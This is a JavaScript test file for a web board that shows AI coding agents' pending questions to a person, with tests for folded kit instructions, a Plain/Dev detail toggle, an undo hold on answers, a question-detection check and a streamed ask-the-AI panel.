// The list's waiting rows as plain data: main text, folded text (null when the disclosure is hidden), open state.
function listRows(items) {
  const p = page();
  p.context.listItems = items;
  return JSON.parse(vm.runInContext(`
    apply({ items: listItems });
    JSON.stringify(Object.fromEntries(listItems.map(({ id }) => { const r = rows.get(id)._refs;
      return [id, { what: r.waitWhat.textContent, whatHidden: r.waitWhat.hidden, next: r.waitNext.hidden ? null : r.waitNextText.textContent, open: !!r.waitNext.open }]; })));
  `, p.context));
}
const listLink = { label: 'PROJ-8', url: 'https://example.atlassian.net/browse/PROJ-8' };
const listItem = (id, extra) => ({ id, title: id, done: false, status: 'waiting', waiting: '', events: [], notes: [], ...extra });
const qaCheck = 'How sure we are table missing in intent.md: run QA on S1 S2 S3, fill evidence.md, sdlc.sh score';

test('B-32 list: beside an agent\'s question about the same work, a kit-only row folds its instruction; elsewhere rows are unchanged', () => {
  const rows = listRows([
    listItem('ask001', { link: listLink, waiting: 'QA 계정 비밀번호를 알려 주세요', sdlc: { slug: 'qa-run', phase: 'evidence', state: '', action: '' } }),
    listItem('kit001', { link: listLink, sdlc: { slug: 'qa-run', phase: 'evidence', state: 'NEEDS-HUMAN', action: qaCheck } }),
    listItem('pure01', { sdlc: { slug: 'pure', phase: 'evidence', state: 'NEEDS-HUMAN', action: 'run QA on S1' } })]);
  assert.deepEqual(rows.ask001, { what: 'QA 계정 비밀번호를 알려 주세요', whatHidden: false, next: null, open: false });
  assert.deepEqual(rows.kit001, { what: '', whatHidden: true, next: qaCheck, open: false }, 'folded, closed by default');
  assert.deepEqual(rows.pure01, { what: 'run QA on S1', whatHidden: false, next: null, open: false }, 'no agent question: unchanged');
});

test('B-32 list: a sibling for other work keeps its own NEEDS-HUMAN step as a task of the person\'s', () => {
  const rows = listRows([
    listItem('ask002', { link: listLink, waiting: 'QA 계정 비밀번호를 알려 주세요' }),
    listItem('own002', { link: listLink, sdlc: { slug: 'deploy-auth', phase: 'deliver', state: 'NEEDS-HUMAN', action: 'authorize the deploy' } })]);
  assert.deepEqual(rows.own002, { what: 'authorize the deploy', whatHidden: false, next: null, open: false });
});

test('B-32 list: an item asking only with a command shows the run ask; its kit action folds', () => {
  const rows = listRows([listItem('exec01', { exec: { argv: ['make', 'deploy'], cwd: '/tmp', why: 'deploy' },
    sdlc: { slug: 'ship', phase: 'deliver', state: 'NEEDS-HUMAN', action: 'ship to stg, then sdlc.sh ship ship stg <sha>' } })]);
  const runAsk = vm.runInContext(`t('run.ask')`, page().context);
  assert.deepEqual(rows.exec01, { what: runAsk, whatHidden: false, next: 'ship to stg, then sdlc.sh ship ship stg <sha>', open: false });
});

// A board whose work document request answers with the given markdown.
async function documentBoard(item, markdown) {
  const p = page('#t=test-token', { fetch: async url => url.startsWith('/api/artifact') ?
    { ok: true, text: async () => JSON.stringify({ markdown, gate: '', sha: 'x' }) } : new Promise(() => {}) });
  boardItems(p, [item]);
  const b = boardPage(p);
  const key = vm.runInContext(`render(); cards.find(card => card.target.id === '${item.id}').key`, b.context);
  vm.runInContext(`select('${key}', false)`, b.context);
  for (let i = 0; i < 5; i++) await new Promise(resolve => setImmediate(resolve));
  assert.ok(p.requests.some(r => r.url.startsWith('/api/artifact')), 'the document was fetched');
  return b.nodes.get('panel-question').textContent;
}
const glanceDoc = '# Intent\n## At a glance\n- **Your call:** approve the old scope?\n';

test('B-32 board: a work document\'s Your call does not replace an agent\'s waiting', async () => {
  const question = await documentBoard(askItem('dddddd', 'v1', '', { waiting: 'stg 배포를 지금 진행해도 될까요?', project: '/tmp/p',
    sdlc: { slug: 'chat-fix', phase: 'deliver', state: 'NEEDS-HUMAN', action: kitAction } }), glanceDoc);
  assert.equal(question, 'stg 배포를 지금 진행해도 될까요?');
});

test('B-32 board: a brief\'s Your call is the agent\'s own words and still leads', async () => {
  const question = await documentBoard(askItem('eeeeee', 'v1', '', { waiting: 'see the brief', brief: '/tmp/brief.md' }), glanceDoc);
  assert.equal(question, 'approve the old scope?');
});

test('B-32 detail: your next step is the agent\'s question; the item\'s kit action sits closed below it', () => {
  const p = page();
  vm.runInContext(`
    items = [{ id: 'abcdef', title: 'PROJ-7 deploy', done: false, status: 'waiting', waiting: 'stg 배포를 지금 진행해도 될까요?',
      sdlc: { slug: 'chat-fix', phase: 'deliver', state: 'NEEDS-HUMAN', action: '${kitAction}' }, events: [], notes: [] }];
    openDetail('abcdef');
  `, p.context);
  const fields = p.nodes.get('detail-fields').children.map(n => n.textContent);
  assert.equal(fields[fields.indexOf('Your next step') + 1], 'stg 배포를 지금 진행해도 될까요?');
  assert.ok(!fields.some(text => /sdlc\.sh/.test(text)), 'the kit action is not a field');
  assert.equal(p.nodes.get('detail-agent-next').hidden, false);
  assert.notEqual(p.nodes.get('detail-agent-next').open, true);
  assert.deepEqual(p.nodes.get('detail-agent-next-list').children.map(li => li.textContent), [kitAction]);
  vm.runInContext(`items = [{ ...items[0], id: 'abcdef', waiting: '', version: 'v2' }]; renderDetail();`, p.context);
  assert.equal(p.nodes.get('detail-agent-next').hidden, true, 'a pure sdlc ask shows no disclosure');
});

test('board reasoning: Uncertain renders below AI pick and Plain/Dev toggle controls technical detail', async () => {
  const md = [
    '# Decision',
    '## At a glance',
    '- **Your call:** Merge `fix/123` with `--no-ff`?',
    '- **AI pick:** Option A — safe rollback',
    '- **Uncertain:** Glob `src/**/*.ts` and `__init__.py` (`mcp__server__tool`) not tested',
    '- **Background:** Some videos fail',
    '',
    '## Summary',
    'Plain reasoning for everyone.',
    '',
    '## 개발자 상세',
    'Commit `abc1234` in `src/video.ts`.',
    '',
    '# Next top heading',
    'Kept outside developer details.'
  ].join('\n');
  const p = page('#t=test-token', { fetch: async url => url.startsWith('/api/artifact') ?
    { ok: true, text: async () => JSON.stringify({ markdown: md, gate: '', sha: 'x' }) } : new Promise(() => {}) });
  boardItems(p, [askItem('ff0011', 'v1', '', { brief: '/tmp/brief.md' })]);
  const b = boardPage(p);
  const key = vm.runInContext(`render(); cards.find(card => card.target.id === 'ff0011').key`, b.context);
  vm.runInContext(`select('${key}', false)`, b.context);
  for (let i = 0; i < 5; i++) await new Promise(resolve => setImmediate(resolve));
  assert.equal(b.nodes.get('panel-uncertain').hidden, false);
  assert.equal(b.nodes.get('panel-question').textContent, 'Merge with ?');
  assert.equal(b.nodes.get('panel-uncertain-text').textContent, 'Glob and () not tested');
  assert.equal(b.nodes.get('panel-mode-plain').attributes['aria-pressed'], 'true');
  assert.equal(b.nodes.get('panel-mode-dev').attributes['aria-pressed'], 'false');
  const split = vm.runInContext(`splitDevSection(${JSON.stringify(md)})`, b.context);
  assert.equal(split.hasDevSection, true);
  assert.ok(!split.plainMarkdown.includes('abc1234'), 'plain markdown hides developer section');
  assert.ok(split.plainMarkdown.includes('# Next top heading'), 'h1 closes developer section');
  const emptyDev = vm.runInContext(`splitDevSection('## Summary\\nOk\\n\\n## Developer details\\n<!-- comment only -->\\n')`, b.context);
  assert.equal(emptyDev.hasDevSection, false, 'comment-only developer section reports no hidden details');
  b.nodes.get('panel-mode-dev').click();
  assert.equal(b.nodes.get('panel-mode-dev').attributes['aria-pressed'], 'true');
  assert.equal(b.nodes.get('panel-question').textContent, 'Merge `fix/123` with `--no-ff`?');
  assert.equal(b.nodes.get('panel-uncertain-text').textContent, 'Glob `src/**/*.ts` and `__init__.py` (`mcp__server__tool`) not tested');
  // Even when the selected card disappears (#panel-gone), toggling mode still updates aria-pressed.
  boardItems(p, []);
  vm.runInContext('render()', b.context);
  b.nodes.get('panel-mode-plain').click();
  assert.equal(b.nodes.get('panel-mode-plain').attributes['aria-pressed'], 'true');
  assert.equal(b.nodes.get('panel-mode-dev').attributes['aria-pressed'], 'false');
});

test('dev mode: surfaces ## 개발자 상세 inline with tab indicator, and explains when a card has none', async () => {
  const withDevMd = '# Decision\n## At a glance\n- **Your call:** Proceed?\n\n## 개발자 상세\n- Commit `abc1234` in `src/player.ts:42`\n';
  const plainMd = '# Decision\n## At a glance\n- **Your call:** Keep counting?\n';
  const p = page('#t=test-token', { fetch: async url => {
    if (url.includes('id=aa1111')) return { ok: true, text: async () => JSON.stringify({ markdown: withDevMd, gate: '', sha: 'a' }) };
    if (url.includes('id=bb2222')) return { ok: true, text: async () => JSON.stringify({ markdown: plainMd, gate: '', sha: 'b' }) };
    return new Promise(() => {});
  } });
  boardItems(p, [
    askItem('aa1111', 'v1', '', { brief: '/tmp/a.brief.md', repos: ['web-app'], project: '/abs/project' }),
    askItem('bb2222', 'v1', '', { brief: '/tmp/b.brief.md', project: '/abs/project' }),
    askItem('cc3333', 'v1', '', { project: '', events: [] })
  ]);
  const b = boardPage(p);
  const selectId = id => vm.runInContext(`select(cards.find(c => c.target.id === '${id}').key, false)`, b.context);
  vm.runInContext('render()', b.context);
  selectId('aa1111');
  for (let i = 0; i < 6; i++) await new Promise(resolve => setImmediate(resolve));
  assert.equal(b.nodes.get('panel-dev').hidden, true, 'hidden in Plain mode');
  assert.equal(b.nodes.get('panel-mode-dev').dataset.hasDev, 'true');
  assert.ok(b.nodes.get('panel-mode-dev').dataset.tip);
  b.nodes.get('panel-mode-dev').click();
  for (let i = 0; i < 6; i++) await new Promise(resolve => setImmediate(resolve));
  assert.equal(b.nodes.get('panel-dev').hidden, false, 'shown immediately in Dev mode');
  assert.equal(b.nodes.get('panel-dev-meta').hidden, false);
  assert.ok(b.nodes.get('panel-dev-meta').children.some(n => n.textContent.includes('web-app')));
  assert.equal(b.nodes.get('panel-dev-doc').hidden, false);
  assert.match(b.nodes.get('panel-dev-doc').innerHTML, /abc1234/);
  assert.equal(b.nodes.get('panel-dev-empty').hidden, true);
  // Card without ## 개발자 상세 but with metadata -> shows metadata + devMetaOnly hint.
  selectId('bb2222');
  for (let i = 0; i < 6; i++) await new Promise(resolve => setImmediate(resolve));
  assert.equal(b.nodes.get('panel-mode-dev').dataset.hasDev, 'false');
  assert.equal(b.nodes.get('panel-mode-dev').dataset.tip, undefined);
  assert.equal(b.nodes.get('panel-dev').hidden, false);
  assert.equal(b.nodes.get('panel-dev-doc').hidden, true);
  assert.equal(b.nodes.get('panel-dev-empty').hidden, false);
  assert.equal(b.nodes.get('panel-dev-empty').textContent, p.context.todoPage.t('panel.devMetaOnly'));
  // Bare card without metadata or dev section -> shows devEmpty hint.
  selectId('cc3333');
  assert.equal(b.nodes.get('panel-dev-meta').hidden, true);
  assert.equal(b.nodes.get('panel-dev-empty').hidden, false);
  assert.equal(b.nodes.get('panel-dev-empty').textContent, p.context.todoPage.t('panel.devEmpty'));
  // Switching back to Plain hides #panel-dev again.
  b.nodes.get('panel-mode-plain').click();
  assert.equal(b.nodes.get('panel-dev').hidden, true);
});

// ---------- asking the AI, the undo hold and the question check ----------
// A board whose timers are run by hand and whose /api/ask streams what the test writes.
async function askingBoard(list, { engines = [{ id: 'claude', label: 'Claude' }, { id: 'codex', label: 'Codex' }], messages = [], failing = false, narrow = false, storedMode } = {}) {
  const timers = new Map();
  let next = 0, push = null;
  const p = page('#t=test-token', { fetch: async (url, options) => {
    if (url.startsWith('/api/ask?') && failing) return { ok: false, status: 400, text: async () => 'no node' };
    if (url.startsWith('/api/ask?')) return { ok: true, text: async () => JSON.stringify({ engines, engine: 'codex', messages, ...(engines.length ? {} : { off: 'config' }) }) };
    if (url === '/api/ask' && JSON.parse(options.body).op) return { ok: true, text: async () => '{"ok":true}' };
    if (url === '/api/ask') {
      const body = new ReadableStream({ start(stream) {
        push = line => line === null ? stream.close() : stream.enqueue(new TextEncoder().encode(line));
        options.signal.addEventListener('abort', () => stream.error(new Error('aborted')));
      } });
      return { ok: true, body };
    }
    return url === '/api/item' ? { ok: true, text: async () => '{}' } : new Promise(() => {});
  } });
  boardItems(p, list);
  const said = [];
  p.context.todoPage.announce = text => said.push(text);
  if (storedMode) p.context.localStorage.setItem('sdlc-todo.detailMode', storedMode);
  const b = boardPage(p, { matchMedia: () => ({ matches: narrow, addEventListener() {} }),
    setTimeout: (fn, ms) => { timers.set(++next, { fn, ms }); return next; }, clearTimeout: id => timers.delete(id) });
  if (narrow) vm.runInContext('openDetail(items[0].id)', p.context);
  else vm.runInContext(`render(); select(cards.find(card => card.target.id === '${list[0].id}').key, false)`, b.context);
  const tick = async () => { for (let i = 0; i < 6; i++) await new Promise(resolve => setImmediate(resolve)); };
  await tick();
  const due = ms => { for (const [id, timer] of [...timers]) if (timer.ms === ms) { timers.delete(id); timer.fn(); } };
  const asked = () => p.requests.filter(r => r.url === '/api/ask').map(r => JSON.parse(r.options.body));
  return { p, b, tick, due, asked, said, push: line => push(line), $: id => b.nodes.get(id), sent: () => requested(p), words: (key, vars) => p.context.todoPage.t(key, vars) };
}
const typeIn = (field, text) => { field.value = text; field.listeners.input(); };

test('undo: a choice goes out after 8 seconds; undo sends nothing and gives the typed words back', async () => {
  const a = await askingBoard([askItem('aaaaaa', 'v1', '', { choices: ['A안', 'B안'] }), askItem('bbbbbb', 'v1', '')]);
  a.b.key('1');
  assert.equal(a.$('undo').hidden, false);
  assert.deepEqual(a.sent(), [], 'nothing is sent yet');
  assert.equal(vm.runInContext('todoPage.busy()', a.b.context), true, 'a held answer keeps the window');
  assert.equal(a.$('panel-choices').children[1].disabled, true, 'the item rests meanwhile');
  a.due(8000);
  assert.deepEqual(a.sent(), [{ id: 'aaaaaa', version: 'v1', op: 'reply', text: 'A안' }]);
  assert.equal(a.$('undo').hidden, true);
  await a.tick();
  typeIn(a.$('panel-reply-text'), '직접 쓴 답');
  a.$('panel-reply').requestSubmit();
  assert.equal(a.$('panel-reply-text').value, '');
  a.$('undo-button').click();
  assert.equal(a.$('panel-reply-text').value, '직접 쓴 답');
  a.due(8000);
  assert.equal(a.sent().length, 1, 'undo sends nothing');
});

test('undo: the next answer and leaving the page send what is held at once; a page handed over leaves it to the next', async () => {
  const a = await askingBoard([askItem('aaaaaa', 'v1', '', { choices: ['A안'] }), askItem('bbbbbb', 'v1', '', { choices: ['B안'] })]);
  a.b.key('1');
  a.b.key('j');
  a.b.key('1');
  assert.deepEqual(a.sent().map(body => body.text), ['A안'], 'a new answer sends the one before it');
  a.b.winListeners.pagehide();
  assert.deepEqual(a.sent().map(body => body.text), ['A안', 'B안']);
  assert.equal(a.p.requests.filter(r => r.url === '/api/item').at(-1).options.keepalive, true, 'it outlives the page');
  const c = await askingBoard([askItem('aaaaaa', 'v1', '', { choices: ['A안'] })]);
  c.b.key('1');
  const carried = JSON.parse(vm.runInContext('JSON.stringify(todoPage.carry().board.drafts)', c.b.context));
  assert.deepEqual([carried[0][0], carried[0][1].reply, carried[0][1].request.body.text], ['held:aaaaaa', 'A안', 'A안']);
  c.b.winListeners.pagehide();
  assert.deepEqual(c.sent(), [], 'not sent twice');
});

test('question check: the wording that asks and the wording that answers (real replies)', () => {
  for (const text of ['이거 연관 티켓 뭐야', '무엇이 위험한 거고 뭘해야하는거야', 'D125 가 뭔데', '무슨 말인지 좀 더 쉽게 설명 필요', '?', '의도가 뭔데',
    '지금은 이슈 해결됐나?', '네  jwt 토큰에서 확인하는거  맞나', 'why does this need a VPN?', 'what is D125']) assert.equal(status.looksLikeQuestion(text), true, text);
  for (const text of ['지라에 무슨 열쇠로 어떻게 했는지 좀 더 자세히 기재', '우선 어떻게 개발했는지 상세 내용 첨부', '실제 이슈인지 확인',
    '밖으로 내가 직접 빼는 건 불가 yml 만 활용 가능', '시험 실패 이슈도 해결', '셤 실패 해결 후 넘어가기', 'continue', '네', '승인', '실제 쓰이는 영상으로 확인',
    '내가 뭘해야하는지 설명 지라 댓글에 내용 추가', '조치했어요', 'Jira에 답했어요', '아직이에요']) assert.equal(status.looksLikeQuestion(text), false, text);
});

test('question check: a question in the answer box goes to the AI or, when chosen, out as typed; with ask off it is sent', async () => {
  const a = await askingBoard([askItem('aaaaaa', 'v1', '')]);
  const submit = async text => { typeIn(a.$('panel-reply-text'), text); a.$('panel-reply').requestSubmit(); await a.tick(); };
  await submit('D125 가 뭔데');
  assert.equal(a.$('panel-guard').hidden, false);
  a.due(8000);
  assert.deepEqual(a.sent(), [], 'nothing is held or sent');
  a.$('panel-guard-send').click();
  a.due(8000);
  assert.deepEqual(a.sent().map(body => body.text), ['D125 가 뭔데']);
  await a.tick();
  await submit('의도가 뭔데');
  a.$('panel-guard-ask').click();
  await a.tick();
  assert.deepEqual(a.asked(), [{ id: 'aaaaaa', engine: 'codex', text: '의도가 뭔데', lang: 'en', detail: 'plain' }]);
  assert.equal(a.$('panel-reply-text').value, '');
  const off = await askingBoard([askItem('aaaaaa', 'v1', '')], { engines: [] });
  typeIn(off.$('panel-reply-text'), '의도가 뭔데');
  off.$('panel-reply').requestSubmit();
  await off.tick();
  off.due(8000);
  assert.equal(off.sent().length, 1, 'no AI to ask: an ordinary answer');
  // A check that failed decides nothing: the person does, and the words stay in the answer box.
  const unknown = await askingBoard([askItem('aaaaaa', 'v1', '')], { failing: true });
  typeIn(unknown.$('panel-reply-text'), '의도가 뭔데');
  unknown.$('panel-reply').requestSubmit();
  await unknown.tick();
  unknown.$('panel-guard-ask').click();
  await unknown.tick();
  unknown.due(8000);
  assert.deepEqual([unknown.sent(), unknown.asked()], [[], []]);
  assert.deepEqual([unknown.$('panel-guard').hidden, unknown.$('panel-reply-text').value, unknown.$('ask-retry').hidden], [false, '의도가 뭔데', false]);
});

test('ask: the selected tab sets the detail for each question, and list details always ask in plain words', async () => {
  const items = [askItem('aaaaaa', 'v1', '')];
  const board = await askingBoard(items);
  const submit = async a => {
    typeIn(a.$('ask-text'), '왜 그런가요?');
    a.$('ask-form').requestSubmit();
    await a.tick();
    a.push('{"done":true,"message":{"text":"답"}}\n');
    await a.tick();
  };
  await submit(board);
  assert.equal(board.$('ask-mode-hint').hidden, true);
  assert.ok(!board.$('ask-named').children.some(b => b.textContent === board.words('ask.named.code')));
  board.$('panel-mode-dev').click();
  assert.equal(board.$('ask-mode-hint').hidden, false);
  assert.equal(board.$('ask-named').children.at(-1).textContent, board.words('ask.named.code'));
  await submit(board);
  assert.deepEqual(board.asked().map(body => body.detail), ['plain', 'dev']);
  const storedMode = board.p.context.localStorage.getItem('sdlc-todo.detailMode');
  assert.equal(storedMode, 'dev');
  const list = await askingBoard(items, { narrow: true, storedMode });
  await submit(list);
  assert.deepEqual(list.asked().map(body => body.detail), ['plain']);
});

test('ask: steps, text and the final message show; the field and the page stay the person\'s', async () => {
  const a = await askingBoard([askItem('aaaaaa', 'v1', '')]);
  a.$('ask-own').click();
  await a.tick();
  typeIn(a.$('ask-text'), '무슨 일인가요');
  a.$('ask-form').requestSubmit();
  await a.tick();
  assert.equal(a.$('ask-text').value, '');
  a.push('{"step":{"kind":"context"}}\n\n{"step":{"kind":"re');
  a.push('ad","name":"intent.md"}}\n');
  await a.tick();
  assert.equal(a.$('ask-steps').textContent, `${a.words('ask.step.context')} · ${a.words('ask.step.read', { name: 'intent.md' })}`);
  a.push('{"text":"첫 **줄**"}\n');
  await a.tick();
  assert.match(a.$('ask-partial').innerHTML, /<strong>줄<\/strong>/);
  typeIn(a.$('ask-text'), '이어서 물을 것');
  a.push('{"done":true,"message":{"role":"ai","engine":"codex","text":"끝 <b>답</b>","read":["intent.md"],"where":"fix/A · abc1234","seconds":17}}\n');
  await a.tick();
  assert.equal(a.$('ask-pending').hidden, true);
  const [question, body, meta, move] = a.$('ask-log').children[0].children;
  assert.equal(question.textContent, '무슨 일인가요');
  assert.match(body.innerHTML, /&lt;b&gt;/, 'the answer is escaped markdown');
  assert.equal(meta.textContent, `Codex · ${a.words('ask.read', { names: 'intent.md' })} · fix/A · abc1234 · ${a.words('ask.seconds', { count: 17 })}`);
  assert.equal(a.$('ask-text').value, '이어서 물을 것', 'typed meanwhile, kept');
  assert.deepEqual(a.said, [a.words('ask.started', { engine: 'Codex' }), a.words('ask.finished')], 'only start and end are announced');
  body.textContent = '끝 답';
  body.querySelector = () => null;
  move.listeners.click();
  assert.equal(a.$('panel-reply-text').value, '끝 답');
  assert.deepEqual(a.sent(), [], 'moving an answer sends nothing');
});

test('ask: an error and a cut stream keep the question in the field; Stop aborts the request', async () => {
  for (const [line, key] of [['{"error":{"code":"login","detail":""}}\n', 'ask.error.login'], [null, 'ask.error.closed']]) {
    const a = await askingBoard([askItem('aaaaaa', 'v1', '')]);
    typeIn(a.$('ask-text'), '왜 그런가요');
    a.$('ask-form').requestSubmit();
    await a.tick();
    a.push(line);
    await a.tick();
    assert.equal(a.$('ask-error').textContent, a.words(key, { detail: '' }));
    assert.equal(a.$('ask-text').value, '왜 그런가요');
  }
  const a = await askingBoard([askItem('aaaaaa', 'v1', '')]);
  typeIn(a.$('ask-text'), '왜 그런가요');
  a.$('ask-form').requestSubmit();
  await a.tick();
  a.$('ask-stop').click();
  await a.tick();
  assert.equal(a.p.requests.find(r => r.url === '/api/ask').options.signal.aborted, true);
  assert.equal(a.$('ask-text').value, '왜 그런가요');
  assert.equal(a.$('ask-error').hidden, true, 'stopping is not an error');
});

test('ask: the section is open until closed and reads the card that is stopped on; a closed one reads nothing', async () => {
  const a = await askingBoard(['aaaaaa', 'bbbbbb', 'cccccc'].map(id => askItem(id, 'v1', '')));
  const reads = () => a.p.requests.filter(r => r.url.startsWith('/api/ask?')).map(r => r.url.slice(-6));
  assert.deepEqual([a.$('ask-body').hidden, a.$('ask-toggle').getAttribute('aria-expanded')], [false, 'true']);
  assert.deepEqual(reads(), ['aaaaaa']);
  for (const _ of 'bca') a.b.key('j');
  a.b.key('j');
  await a.tick();
  assert.deepEqual(reads(), ['aaaaaa', 'bbbbbb'], 'one at a time, and the last card is the one on screen');
  a.$('ask-toggle').click();
  a.b.key('j');
  await a.tick();
  assert.equal(reads().length, 2);
  a.b.key('q');
  await a.tick();
  assert.deepEqual(reads().slice(2), ['cccccc']);
});

test('ask: the own-words field is folded until asked for; Q or words in it unfold it', async () => {
  const a = await askingBoard([askItem('aaaaaa', 'v1', ''), askItem('bbbbbb', 'v1', '')]);
  assert.deepEqual([a.$('ask-form').hidden, a.$('ask-own').hidden, a.$('ask-own').getAttribute('aria-expanded')], [true, false, 'false']);
  a.$('ask-own').click();
  assert.deepEqual([a.$('ask-form').hidden, a.$('ask-own').hidden], [false, true]);
  assert.equal(a.b.context.document.activeElement, a.$('ask-text'));
  a.b.key('j');
  await a.tick();
  assert.equal(a.$('ask-form').hidden, true, 'another card starts folded');
  a.b.key('q');
  assert.equal(a.$('ask-form').hidden, false, 'Q opens the field to type in');
  assert.equal(a.b.context.document.activeElement, a.$('ask-text'));
  // A ready question that fails comes back into the field, which unfolds; focus left on the folded button follows it.
  const f = await askingBoard([askItem('aaaaaa', 'v1', '')]);
  assert.equal(f.$('ask-form').hidden, true);
  const [what] = f.$('ask-named').children;
  what.click();
  await f.tick();
  f.$('ask-own').focus();
  f.push('{"error":{"code":"login","detail":""}}\n');
  await f.tick();
  assert.deepEqual([f.$('ask-form').hidden, f.$('ask-own').hidden, f.$('ask-text').value], [false, true, what.textContent]);
  assert.equal(f.b.context.document.activeElement, f.$('ask-text'));
});

test('ask: New conversation waits like an answer; undo restores it, otherwise it clears', async () => {
  const messages = [{ role: 'you', text: '질문' }, { role: 'ai', engine: 'codex', text: '답', read: [], where: '', seconds: 3 }];
  const a = await askingBoard([askItem('aaaaaa', 'v1', '')], { messages });
  a.$('ask-clear').click();
  assert.equal(a.$('ask-log').children.length, 0);
  a.$('undo-button').click();
  assert.equal(a.$('ask-log').children.length, 1);
  a.due(8000);
  assert.deepEqual(a.asked(), []);
  a.$('ask-clear').click();
  a.due(8000);
  assert.deepEqual(a.asked(), [{ id: 'aaaaaa', op: 'clear' }]);
});
